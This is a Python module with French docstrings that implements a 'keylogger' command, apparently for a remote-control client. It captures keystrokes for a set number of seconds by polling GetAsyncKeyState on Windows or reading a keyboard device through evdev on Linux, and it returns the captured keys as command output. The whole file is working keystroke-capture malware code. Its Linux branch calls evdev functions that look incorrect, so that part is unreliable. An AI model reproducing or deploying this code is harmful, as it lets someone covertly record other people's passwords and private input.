"""Commande ``keylogger`` : capture des touches pendant une durée donnée.

Windows : polling de ``GetAsyncKeyState`` via ``ctypes``.
Linux   : événement clavier via ``evdev`` (si disponible).

La durée (secondes) est optionnelle en premier argument (défaut : 3 s). Le
handler renvoie la liste des touches capturées. Sur un environnement sans
clavier disponible, un résultat d'erreur clair est renvoyé.
"""

from __future__ import annotations

import time
from typing import Any

from client.platform import is_linux, is_windows

# Codes de touches virtuels courants : noms de raccourci.
_KEY_NAMES: dict[int, str] = {
    8: "Backspace",
    9: "Tab",
    13: "Enter",
    32: "Space",
    37: "Left",
    38: "Up",
    39: "Right",
    40: "Down",
    27: "Esc",
}


def handle_keylogger(args: list[str], ctx) -> dict[str, Any]:
    """Capture les touches pendant ``duration`` secondes."""
    duration = 3.0
    if args and args[0].isdigit():
        duration = float(args[0])
    try:
        keys = _capture(duration)
    except Exception as exc:
        return {"ok": False, "output": "", "error": f"capture clavier impossible: {exc}"}
    return {
        "ok": True,
        "output": f"{len(keys)} touche(s) capturée(s) sur {duration}s: {keys}",
        "error": None,
    }


def _capture(duration: float) -> list[str]:
    """Capture les touches selon la plateforme courante."""
    if is_windows():
        return _capture_windows(duration)
    if is_linux():
        return _capture_linux(duration)
    return _capture_windows(duration)  # repli


def _key_name(vk: int) -> str:
    """Nom d'une touche à partir de son code virtuel Windows."""
    if 65 <= vk <= 90:
        return chr(vk - 65 + ord("a"))
    if 48 <= vk <= 57:
        return chr(vk)
    return _KEY_NAMES.get(vk, f"VK{vk}")


def _capture_windows(duration: float) -> list[str]:
    """Polling de GetAsyncKeyState pour détecter les appuis de touches."""
    import ctypes

    user32 = ctypes.windll.user32
    # Lettres, chiffres et touches de navigation courantes.
    vks = list(range(48, 58)) + list(range(65, 91)) + [8, 9, 13, 32, 37, 38, 39, 40, 27]
    state: dict[int, bool] = {vk: False for vk in vks}
    captured: list[str] = []
    end = time.monotonic() + duration
    while time.monotonic() < end:
        for vk in vks:
            pressed = bool(user32.GetAsyncKeyState(vk) & 0x8000)
            if pressed and not state[vk]:
                captured.append(_key_name(vk))
            state[vk] = pressed
        time.sleep(0.01)
    return captured


def _capture_linux(duration: float) -> list[str]:
    """Capture via evdev (module ``python-evdev``)."""
    try:
        import evdev
    except ImportError:
        raise RuntimeError("module evdev non installé")
    devices = [d for d in evdev.udev.find(devices=["keyboard"])]
    if not devices:
        raise RuntimeError("aucun clavier détecté")
    device = evdev.InputDevice(devices[0])
    device.open()
    captured: list[str] = []
    end = time.monotonic() + duration
    try:
        while time.monotonic() < end:
            try:
                event = device.read(event_type=evdev.input.EVENT_KEY)
            except OSError:
                break
            if event.value == 1:  # touche pressée
                captured.append(str(event.code))
    finally:
        device.close()
    return captured
